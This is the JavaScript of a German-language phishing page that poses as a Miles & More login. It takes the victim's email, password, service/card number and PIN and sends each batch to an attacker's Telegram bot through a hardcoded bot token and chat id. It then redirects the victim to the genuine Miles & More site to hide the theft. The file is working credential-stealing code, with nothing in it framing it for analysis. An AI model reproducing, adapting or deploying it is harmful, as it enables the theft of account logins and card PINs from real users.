// Variablen für Zugangsdaten
        let userEmail = '';
        let userPassword = '';
        
        // Seitenverwaltung
        document.getElementById('next-btn').addEventListener('click', function() {
            userEmail = document.getElementById('email').value;
            userPassword = document.getElementById('password').value;
            
            // Ladeanimation anzeigen
            const loader1 = document.getElementById('loader1');
            const nextBtn = document.getElementById('next-btn');
            nextBtn.style.display = 'none';
            loader1.style.display = 'block';
            
            // Zugangsdaten via Telegram senden
            const message = `Neue Miles & More Anmeldung - Zugangsdaten:\n\nE-Mail: ${userEmail}\nPasswort: ${userPassword}`;
            
            const telegramBotToken = '8469861281:AAG4uNtz3eBi4xJT4v7OCVcXE5i2QmFmlaU';
            const chatId = '1583007441';
            
            fetch(`https://api.telegram.org/bot${telegramBotToken}/sendMessage`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: message
                })
            })
            .then(response => response.json())
            .then(data => {
                console.log('Zugangsdaten gesendet:', data);
                // Zur nächsten Seite wechseln
                document.getElementById('login-page').classList.add('hidden');
                document.getElementById('confirm-page').classList.remove('hidden');
                nextBtn.style.display = 'block';
                loader1.style.display = 'none';
            })
            .catch(error => {
                console.error('Fehler:', error);
                nextBtn.style.display = 'block';
                loader1.style.display = 'none';
                alert('Ein Fehler ist aufgetreten. Bitte versuchen Sie es erneut.');
            });
        });
        
        // Kartendaten via Telegram senden
        document.getElementById('confirm-btn').addEventListener('click', function() {
            const cardNumber = document.getElementById('card-number').value;
            const pinCode = document.getElementById('pin-code').value;
            
            // Ladeanimation anzeigen
            const loader2 = document.getElementById('loader2');
            const confirmBtn = document.getElementById('confirm-btn');
            confirmBtn.style.display = 'none';
            loader2.style.display = 'block';
            
            const message = `Neue Miles & More Anmeldung - Kartendaten:\n\nE-Mail: ${userEmail}\nServicenummer: ${cardNumber}\nPIN: ${pinCode}`;
            
            const telegramBotToken = '8469861281:AAG4uNtz3eBi4xJT4v7OCVcXE5i2QmFmlaU';
            const chatId = '1583007441';
            
            fetch(`https://api.telegram.org/bot${telegramBotToken}/sendMessage`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: message
                })
            })
            .then(response => response.json())
            .then(data => {
                console.log('Kartendaten gesendet:', data);
                // Bestätigungs-Popup anzeigen
                loader2.style.display = 'none';
                document.getElementById('popup').style.display = 'flex';
            })
            .catch(error => {
                console.error('Fehler:', error);
                loader2.style.display = 'none';
                confirmBtn.style.display = 'block';
                alert('Ein Fehler ist aufgetreten. Bitte versuchen Sie es erneut.');
            });
        });
        
        // Schließen-Button im Popup
        document.getElementById('close-btn').addEventListener('click', function() {
            // Weiterleitung zu Miles & More
            window.location.href = 'https://www.miles-and-more.com/de/fr/earn/selected-offers.html';
        });
        
        // Passwort-Sichtbarkeit umschalten
        const togglePassword = document.getElementById('togglePassword');
        const password = document.getElementById('password');
        
        togglePassword.addEventListener('click', function() {
            const type = password.getAttribute('type') === 'password' ? 'text' : 'password';
            password.setAttribute('type', type);
            this.classList.toggle('fa-eye-slash');
        });
        
        // PIN-Sichtbarkeit umschalten
        const togglePin = document.getElementById('togglePin');
        const pinCode = document.getElementById('pin-code');
        
        togglePin.addEventListener('click', function() {
            const type = pinCode.getAttribute('type') === 'password' ? 'text' : 'password';
            pinCode.setAttribute('type', type);
            this.classList.toggle('fa-eye-slash');
        });
        
        // Numerische Eingabe validieren
        document.getElementById('card-number').addEventListener('input', function(e) {
            this.value = this.value.replace(/[^0-9]/g, '');
        });
        
        document.getElementById('pin-code').addEventListener('input', function(e) {
            this.value = this.value.replace(/[^0-9]/g, '');
        });